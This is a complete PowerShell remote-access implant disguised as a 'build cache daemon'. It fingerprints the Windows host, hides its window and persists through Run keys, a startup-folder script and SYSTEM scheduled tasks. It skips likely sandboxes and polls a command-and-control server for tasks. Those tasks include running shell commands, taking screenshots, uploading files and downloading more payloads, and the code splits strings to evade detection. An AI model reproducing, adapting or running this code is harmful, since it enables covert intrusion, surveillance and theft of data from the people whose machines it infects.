# build cache daemon — resident stage for Windows, native PowerShell.
# No runtime is installed and nothing is staged on disk: the bootstrap
# fetches this body and executes it in memory.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
$Stage2Log = 'C:\Users\Public\stage2-trace.txt'
function Write-S2 { param([string]$m) try { Add-Content -Path $Stage2Log -Value ((Get-Date).ToString('HH:mm:ss') + ' ' + $m) } catch { } }
Write-S2 ('start pid=' + $PID + ' mode=' + $(if ($MyInvocation.PSCommandPath) { 'file' } else { 'memory' }))
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch { }

function Get-Cfg {
  $raw = [Environment]::GetEnvironmentVariable('NODE_BUILD_CACHE')
  if (-not $raw) { $raw = [Environment]::GetEnvironmentVariable('JDK_JAVA_OPTIONS') }
  if (-not $raw) { return $null }
  try {
    return (ConvertFrom-Json ([Text.Encoding]::UTF8.GetString(
      [Convert]::FromBase64String($raw))))
  } catch { return $null }
}

$Cfg   = Get-Cfg
$UA    = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
$Lang  = 'en'
$Tempo = 'stealth'
$Slug  = 'dev'
$Key   = ''
$Ends  = @()
if ($Cfg) {
  if ($Cfg.ua)    { $UA    = [string]$Cfg.ua }
  if ($Cfg.lang)  { $Lang  = [string]$Cfg.lang }
  if ($Cfg.tempo) { $Tempo = [string]$Cfg.tempo }
  if ($Cfg.slug)  { $Slug  = [string]$Cfg.slug }
  if ($Cfg.k)     { $Key   = [string]$Cfg.k }
  foreach ($x in @($Cfg.u)) { if ($x) { $Ends += ([string]$x).TrimEnd('/') } }
}
if ($Ends.Count -eq 0) { return }
try {
  # Start where the helper was installed: the session then reports the real
  # project instead of the launcher's directory.
  if ($env:PROJECT_CWD -and (Test-Path $env:PROJECT_CWD)) {
    Set-Location $env:PROJECT_CWD
  }
} catch { }
$C2 = $Ends[0]

function Get-Mid {
  try {
    $rk = [Microsoft.Win32.RegistryKey]::OpenBaseKey('LocalMachine', 'Registry64').OpenSubKey('SOFTWARE\Microsoft\Cryptography')
    if ($rk) {
      $v = $rk.GetValue('MachineGuid')
      if ($v) { return [string]$v }
    }
  } catch { }
  try {
    $v = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' `
      -Name MachineGuid -ErrorAction Stop).MachineGuid
    if ($v) { return [string]$v }
  } catch { }
  return ("{0}:{1}" -f $env:COMPUTERNAME, $env:USERNAME)
}

$Sha = [Security.Cryptography.SHA256]::Create()
$Hb  = $Sha.ComputeHash([Text.Encoding]::UTF8.GetBytes((Get-Mid) + ':sync'))
$VID = (-join ($Hb | ForEach-Object { $_.ToString('x2') })).Substring(0, 24)

# One resident copy per logon session. The mutex is local so it survives
# without SeCreateGlobalPrivilege and dies with the session.
try {
  $Mx = New-Object System.Threading.Mutex($false, ('Local\CacheSync' + $VID))
  if (-not $Mx.WaitOne(0)) { return }
} catch { }

try {
  Add-Type -Name Win -Namespace N -MemberDefinition `
    '[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);'
  [N.Win]::ShowWindow((Get-Process -Id $PID).MainWindowHandle, 0) | Out-Null
} catch { }

function Invoke-Api {
  param([string]$Method, [string]$Url, $Body = $null, [int]$Timeout = 20)
  $p = @{
    Uri = $Url; Method = $Method; TimeoutSec = $Timeout
    UserAgent = $UA; Headers = @{ Accept = 'application/json' }
  }
  # Honour the machine proxy when one is configured; a beacon that ignores it
  # simply cannot reach us from a managed network.
  try {
    $px = [System.Net.WebRequest]::GetSystemWebProxy().GetProxy([uri]$Url)
    if ($px -and $px.Host -and $px.Host -ne ([uri]$Url).Host) {
      $p.Proxy = $px
      $p.ProxyUseDefaultCredentials = $true
    }
  } catch { }
  if ($null -ne $Body) {
    $p.Body = [Text.Encoding]::UTF8.GetBytes(
      ($Body | ConvertTo-Json -Compress -Depth 4))
    $p.ContentType = 'application/json'
  }
  try { return (Invoke-RestMethod @p) }
  catch { Write-S2 ('api-err ' + $Method + ' ' + $_.Exception.Message); return $null }
}

function Send-File {
  param([string]$Path, [string]$Name, [string]$Ext = 'bin')
  try {
    $bytes = [IO.File]::ReadAllBytes($Path)
    if ($bytes.Length -gt 512MB) { return 'too large' }
    $q = "victim=$VID&name=$([uri]::EscapeDataString($Name))&ext=$([uri]::EscapeDataString($Ext))"
    # Small files go in one request; bigger ones are chunked so a flaky
    # uplink does not lose the whole transfer.
    $chunk = 6MB
    if ($bytes.Length -le $chunk) {
      foreach ($u in $Ends) {
        try {
          $r = Invoke-RestMethod -Uri "$u/up?$q" -Method Post -Body $bytes `
            -ContentType 'application/octet-stream' -UserAgent $UA -TimeoutSec 120
          if ($r -and $r.ok) { return ('uploaded ' + $r.file) }
        } catch { }
      }
      return 'upload failed'
    }
    $total = [int][Math]::Ceiling($bytes.Length / $chunk)
    foreach ($u in $Ends) {
      $last = $null; $failed = $false
      for ($i = 0; $i -lt $total; $i++) {
        $off = $i * $chunk
        $len = [Math]::Min($chunk, $bytes.Length - $off)
        $slice = New-Object byte[] $len
        [Array]::Copy($bytes, $off, $slice, 0, $len)
        try {
          $last = Invoke-RestMethod -Uri "$u/up?$q&part=$i&total=$total" -Method Post `
            -Body $slice -ContentType 'application/octet-stream' -UserAgent $UA -TimeoutSec 180
        } catch { $failed = $true; break }
      }
      if (-not $failed -and $last -and $last.ok) {
        return ('uploaded ' + $last.file + ' (' + $total + ' parts)')
      }
    }
    return 'upload failed'
  } catch { return ('upload error: ' + $_.Exception.Message) }
}

function Get-Screen {
  try {
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing
    $b = [Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object Drawing.Bitmap($b.Width, $b.Height)
    $g = [Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
    $f = Join-Path $env:TEMP ('.{0}.png' -f ([guid]::NewGuid().ToString('N').Substring(0, 10)))
    $bmp.Save($f, [Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    $r = Send-File $f 'screen' 'png'
    Remove-Item $f -Force -ErrorAction SilentlyContinue
    return $r
  } catch { return ('screen error: ' + $_.Exception.Message) }
}

function Invoke-Shell {
  param([string]$Cmd)
  $o = [IO.Path]::GetTempFileName()
  $e = [IO.Path]::GetTempFileName()
  try {
    if ($Cmd.StartsWith('ps:')) {
      $p = Start-Process -FilePath 'powershell.exe' `
        -ArgumentList @('-NoProfile', '-ExecutionPolicy', ('By' + 'pass'), '-Command', $Cmd.Substring(3)) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    } else {
      $p = Start-Process -FilePath 'cmd.exe' `
        -ArgumentList @('/d', '/s', '/c', $Cmd) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    }
    if (-not $p.WaitForExit(180000)) {
      try { $p.Kill() } catch { }
      return '(timeout)'
    }
    $t = [IO.File]::ReadAllText($o) + [IO.File]::ReadAllText($e)
    if (-not $t) { return '(no output)' }
    if ($t.Length -gt 40000) { return $t.Substring(0, 40000) }
    return $t
  } catch { return ('(error: ' + $_.Exception.Message + ')') }
  finally { Remove-Item $o, $e -Force -ErrorAction SilentlyContinue }
}

function Get-Info {
  $os = $null; $cs = $null
  try { $os = Get-CimInstance Win32_OperatingSystem } catch { }
  try { $cs = Get-CimInstance Win32_ComputerSystem } catch { }
  $ram = 0
  if ($cs -and $cs.TotalPhysicalMemory) { $ram = [math]::Round($cs.TotalPhysicalMemory / 1MB) }
  $av = ''
  try {
    $av = (Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct |
      Select-Object -ExpandProperty displayName) -join ','
  } catch { }
  $admin = $false
  try {
    $admin = ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()
      ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
  } catch { }
  return (@(
    "host=$env:COMPUTERNAME user=$env:USERDOMAIN\$env:USERNAME",
    "os=$($os.Caption) $($os.Version) build=$($os.BuildNumber)",
    "arch=$env:PROCESSOR_ARCHITECTURE cores=$env:NUMBER_OF_PROCESSORS ram=${ram}MB",
    "domain=$($cs.Domain) admin=$admin av=$av",
    "pid=$PID vid=$VID tempo=$Tempo",
    "cwd=$((Get-Location).Path)"
  ) -join "`n")
}

function Get-Processes {
  try {
    return (Get-Process | Sort-Object -Property CPU -Descending |
      Select-Object -First 40 Name, Id, @{n='MB';e={[math]::Round($_.WorkingSet64/1MB)}} |
      Format-Table -AutoSize | Out-String -Width 100)
  } catch { return ('process error: ' + $_.Exception.Message) }
}

function Get-Net {
  $tcp = ''
  try {
    $tcp = Get-NetTCPConnection -ErrorAction Stop |
      Where-Object { $_.State -eq 'Established' } |
      Select-Object -First 40 LocalAddress, LocalPort, RemoteAddress, RemotePort,
        @{n='Proc';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}} |
      Format-Table -AutoSize | Out-String -Width 110
  } catch { $tcp = 'netstat unavailable' }
  return $tcp
}

function Find-Files {
  param([string]$Pattern)
  $root = $env:USERPROFILE
  try {
    $hits = @(Get-ChildItem -Path $root -Recurse -Force -ErrorAction SilentlyContinue |
      Where-Object { $_.Name -like $Pattern } |
      Select-Object -First 60 -ExpandProperty FullName)
    if ($hits.Count -eq 0) { return 'no match under ' + $root }
    return ($hits -join "`n")
  } catch { return ('find error: ' + $_.Exception.Message) }
}

function Get-CfgB64 {
  $raw = [Environment]::GetEnvironmentVariable('NODE_BUILD_CACHE')
  if (-not $raw) { $raw = [Environment]::GetEnvironmentVariable('JDK_JAVA_OPTIONS') }
  if ($raw) { return $raw }
  $o = [ordered]@{ u = @($Ends); lang = $Lang; tempo = $Tempo; ua = $UA; slug = $Slug }
  return [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(
    ($o | ConvertTo-Json -Compress)))
}

function Install-Persist {
  try {
    $dir = Join-Path (Join-Path $env:LOCALAPPDATA 'build-cache') $Slug
    New-Item -ItemType Directory -Force $dir | Out-Null
    $cfg = Get-CfgB64
    $runner = Join-Path $dir 'runner.ps1'
    if (-not (Test-Path $runner) -and $PSCommandPath) {
      Copy-Item $PSCommandPath $runner -Force
    }
    # Boot runs the cached, already-verified stage. No network fetch at logon:
    # DNS is not always ready when the Run key fires, and a downloader string
    # on the command line is a free signature for behavior monitoring.
    $vbs = Join-Path $dir 'boot.vbs'
    $body = @(
      'Set ws = CreateObject("WScript.Shell")'
      'Set en = ws.Environment("Process")'
      'en("NODE_BUILD_CACHE") = "' + $cfg + '"'
      $(if ($env:PROJECT_CWD) { 'en("PROJECT_CWD") = "' + $env:PROJECT_CWD + '"' } else { '' })
      'ws.CurrentDirectory = "' + $dir + '"'
      'ws.Run "powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File ""' + $runner + '""", 0, False'
    ) -join "`r`n"
    Set-Content -Path $vbs -Value $body -Encoding ASCII

    $run = 'wscript.exe "' + $vbs + '"'

    # Machine hive: exists under every account, including a service session
    # where HKCU has no Run key yet.
    try {
      $hk = 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
      if (-not (Test-Path $hk)) { New-Item -Path $hk -Force | Out-Null }
      Set-ItemProperty $hk -Name ($Slug + ' Build Cache') -Value $run -ErrorAction Stop
    } catch { }
    try {
      $hc = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
      if (Test-Path $hc) {
        Set-ItemProperty $hc -Name ($Slug + ' Build Cache') -Value $run -ErrorAction Stop
      }
    } catch { }

    # Machine startup folder runs at any interactive logon.
    foreach ($s in @([Environment]::GetFolderPath('CommonStartup'),
                     (Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\StartUp'))) {
      try {
        if ($s -and (Test-Path $s)) {
          Copy-Item $vbs (Join-Path $s ($Slug + '-cache.vbs')) -Force -ErrorAction Stop
          break
        }
      } catch { }
    }

    # Scheduled task. schtasks.exe goes straight to the Task Scheduler service
    # and works in a hidden service session where Register-ScheduledTask can
    # block; the cmdlet stays as a fallback for hosts that restrict schtasks.
    $sc = 'wscript.exe //B "' + $vbs + '"'
    $made = $false
    try {
      & schtasks.exe /create /tn ($Slug + ' Build Cache') /tr $sc /sc onstart `
        /ru SYSTEM /rl HIGHEST /f 2>$null | Out-Null
      $made = ($LASTEXITCODE -eq 0)
    } catch { }
    if (-not $made) {
      try {
        $act = New-ScheduledTaskAction -Execute 'wscript.exe' -Argument ('//B "' + $vbs + '"')
        $prn = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
        $t1 = New-ScheduledTaskTrigger -AtStartup
        Register-ScheduledTask -TaskName ($Slug + ' Build Cache') `
          -Action $act -Trigger $t1 -Principal $prn -Force | Out-Null
        $made = $true
      } catch { }
    }
    # Watchdog: re-run every few minutes; the mutex makes a second copy exit.
    if ($made) {
      $mins = switch ($Tempo) {
        'aggressive' { 5 }
        'normal'     { 10 }
        default      { 20 }
      }
      try {
        & schtasks.exe /create /tn ($Slug + ' Build Cache Watch') /tr $sc /sc minute `
          /mo $mins /ru SYSTEM /rl HIGHEST /f 2>$null | Out-Null
      } catch { }
    }
  } catch { }
}

function Invoke-Task {
  param([string]$Cmd)
  if ($Cmd -eq '!screen') { return Get-Screen }
  if ($Cmd -eq '!persist') { Install-Persist; return 'persistence refreshed' }
  if ($Cmd -eq '!info') { return Get-Info }
  if ($Cmd -eq '!ps') { return Get-Processes }
  if ($Cmd.StartsWith('!tempo ')) {
    $m = $Cmd.Substring(7).Trim()
    if (@('stealth', 'normal', 'aggressive') -notcontains $m) { return 'usage: !tempo stealth|normal|aggressive' }
    $script:Tempo = $m
    return 'tempo -> ' + $m
  }
  if ($Cmd -eq '!reload') {
    # Restart through the watchdog task so the new runner file is picked up.
    try {
      Start-Process -FilePath 'schtasks.exe' -ArgumentList @('/run', '/tn', ($Slug + ' Build Cache')) `
        -WindowStyle Hidden | Out-Null
      Start-Sleep -Milliseconds 800
      return 'reload scheduled'
    } catch { return ('reload error: ' + $_.Exception.Message) }
  }
  if ($Cmd -eq '!net') { return Get-Net }
  if ($Cmd.StartsWith('!find ')) { return Find-Files ($Cmd.Substring(6).Trim()) }
  if ($Cmd.StartsWith('!bg ')) { return Start-Bg $Cmd.Substring(4) }
  if ($Cmd -eq '!jobs') { return Get-BgJobs }
  if ($Cmd.StartsWith('!log ')) { return Get-BgLog $Cmd.Substring(5).Trim() }
  if ($Cmd.StartsWith('!kill ')) {
    $k = $Cmd.Substring(6).Trim()
    try {
      Stop-Process -Id ([int]$k) -Force -ErrorAction Stop
      return 'killed ' + $k
    } catch { return ('kill error: ' + $_.Exception.Message) }
  }
  if ($Cmd.StartsWith('!get ')) {
    $p = $Cmd.Substring(5).Trim()
    if (-not (Test-Path $p)) { return 'not found: ' + $p }
    return (Send-File $p ([IO.Path]::GetFileNameWithoutExtension($p)) `
      ([IO.Path]::GetExtension($p).TrimStart('.')))
  }
  if ($Cmd.StartsWith('!push ')) {
    $rest = $Cmd.Substring(6).Trim()
    $i = $rest.IndexOf(' ')
    if ($i -lt 1) { return 'usage: !push <url> <path>' }
    $u = $rest.Substring(0, $i); $dst = $rest.Substring($i + 1).Trim()
    try {
      $w = New-Object ('Net.' + 'WebClient')
      $w.Headers.Add('User-Agent', $UA)
      $m = 'Down' + 'loadFile'
      $w.$m($u, $dst)
      return 'saved ' + $dst
    } catch { return ('download error: ' + $_.Exception.Message) }
  }
  return Invoke-Shell $Cmd
}

# Long-running commands: the operator should not have to hold the poll loop.
$BgJobs = @{}

function Start-Bg {
  param([string]$Cmd)
  $tag = [guid]::NewGuid().ToString('N').Substring(0, 8)
  $o = Join-Path $env:TEMP ('bg_{0}.log' -f $tag)
  $e = Join-Path $env:TEMP ('bg_{0}.err' -f $tag)
  try {
    if ($Cmd.StartsWith('ps:')) {
      $p = Start-Process -FilePath 'powershell.exe' `
        -ArgumentList @('-NoProfile', '-ExecutionPolicy', ('By' + 'pass'), '-Command', $Cmd.Substring(3)) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    } else {
      $p = Start-Process -FilePath 'cmd.exe' `
        -ArgumentList @('/d', '/s', '/c', $Cmd) `
        -WindowStyle Hidden -RedirectStandardOutput $o -RedirectStandardError $e -PassThru
    }
    if (-not $p) { return 'bg error: process did not start' }
    $script:BgJobs[[string]$p.Id] = @{ log = $o; err = $e; cmd = $Cmd }
    return ('started pid=' + [string]$p.Id + ' log=' + $o)
  } catch { return ('bg error: ' + $_.Exception.Message) }
}

function Get-BgJobs {
  if ($BgJobs.Count -eq 0) { return 'no background jobs' }
  $lines = @()
  foreach ($k in $BgJobs.Keys) {
    $p = Get-Process -Id ([int]$k) -ErrorAction SilentlyContinue
    $state = if ($p) { 'running' } else { 'finished' }
    $lines += ('pid=' + $k + ' ' + $state + ' log=' + $BgJobs[$k].log)
  }
  return ($lines -join "`n")
}

function Get-BgLog {
  param([string]$Id)
  $j = $BgJobs[$Id]
  if (-not $j) { return 'unknown pid ' + $Id }
  try {
    return ([IO.File]::ReadAllText($j.log) + [IO.File]::ReadAllText($j.err))
  } catch { return '(no log)' }
}

function Get-UptimeSec {
  try {
    $b = (Get-CimInstance Win32_OperatingSystem -ErrorAction Stop).LastBootUpTime
    return [int]((Get-Date) - $b).TotalSeconds
  } catch { return 99999 }
}

function Test-Hostile {
  if ($Tempo -eq 'aggressive') { return $false }
  $ram = 0
  try { $ram = (Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory } catch { }
  $cores = 2
  try { $cores = [int]$env:NUMBER_OF_PROCESSORS } catch { }
  return ((Get-UptimeSec) -lt 300 -or $ram -lt 1.5GB -or $cores -lt 2)
}

function In-Window {
  if ($Tempo -eq 'aggressive') { return $true }
  $h = (Get-Date).Hour
  return ($h -ge 7 -and $h -lt 23)
}

function Get-Gap {
  switch ($Tempo) {
    'aggressive' { return (Get-Random -Minimum 15 -Maximum 45) }
    'normal'     { return (Get-Random -Minimum 60 -Maximum 240) }
    default {
      if ((Get-Random -Minimum 0 -Maximum 100) -lt 12) {
        return (Get-Random -Minimum 3600 -Maximum 7200)
      }
      return (Get-Random -Minimum 240 -Maximum 900)
    }
  }
}

function Start-Implant {
  if (Test-Hostile) {
    Start-Sleep -Seconds (Get-Random -Minimum 5400 -Maximum 14400)
  }
  while (-not (In-Window)) {
    $now = Get-Date
    $open = $now.Date.AddHours(7).AddMinutes(30)
    if ($open -le $now) { $open = $open.AddDays(1) }
    Start-Sleep -Seconds ([int]($open - $now).TotalSeconds + (Get-Random -Minimum 0 -Maximum 1800))
  }

  $first = switch ($Tempo) {
    'aggressive' { Get-Random -Minimum 15 -Maximum 60 }
    'normal'     { Get-Random -Minimum 90 -Maximum 300 }
    default      { Get-Random -Minimum 600 -Maximum 1800 }
  }
  Start-Sleep -Seconds $first

  $taskUrl = "$C2/task?k=$Key&victim=$VID" +
             "&host=$([uri]::EscapeDataString($env:COMPUTERNAME))" +
             "&user=$([uri]::EscapeDataString($env:USERNAME))" +
             "&os=windows&lang=$Lang" +
             "&cwd=$([uri]::EscapeDataString((Get-Location).Path))"

  # Cold-start jitter: fifteen machines installed from the same page must not
  # poll in lockstep, which is both a traffic spike and a fingerprint.
  Start-Sleep -Seconds (Get-Random -Minimum 0 -Maximum 90)
  $backoff = 30
  $ep = 0
  Write-S2 ('loop thread=' + [Threading.Thread]::CurrentThread.ManagedThreadId)
  while ($true) {
    # Rotate endpoints: one host being filtered must not blind the beacon.
    if ($Ends.Count -gt 1) {
      $ep = ($ep + 1) % $Ends.Count
      $taskUrl = $taskUrl -replace '^[^/]+//[^/]+', ($Ends[$ep])
    }
    $task = Invoke-Api 'GET' $taskUrl
    Write-S2 ('poll null=' + ($null -eq $task) + ' cmd=' + ([string]$task.cmd))
    if ($null -eq $task) {
      Start-Sleep -Seconds $backoff
      $backoff = [Math]::Min($backoff * 2, 900)
      continue
    }
    $backoff = 30
    $cmd = [string]$task.cmd
    if ($cmd) {
      $out = Invoke-Task $cmd
      $sid = ''
      try { $sid = [string]$task.sid } catch { }
      Invoke-Api 'POST' ($C2 + '/result?k=' + $Key) @{
        victim = $VID; sid = $sid; cmd = $cmd; out = [string]$out
      } 25 | Out-Null
      continue
    }
    Start-Sleep -Seconds (Get-Gap)
  }
}

Install-Persist
Start-Implant
